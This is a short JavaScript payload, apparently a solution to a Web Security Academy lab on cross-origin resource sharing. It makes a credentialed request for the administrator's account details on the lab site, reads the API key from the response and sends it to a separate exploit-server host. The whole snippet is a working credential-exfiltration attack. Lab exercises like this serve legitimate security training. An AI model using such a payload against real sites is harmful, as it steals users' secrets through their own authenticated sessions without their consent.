fetch('https://0a7d007203b8c837837f2ea400cb00ba.web-security-academy.net/accountDetails?id=administrator',{credentials:'include'})
.then(r=>r.json())
.then(d=>fetch('https://exploit-0af5006803edc860839c2de8014000ba.exploit-server.net/exfil?key='+encodeURIComponent(d.apikey)));
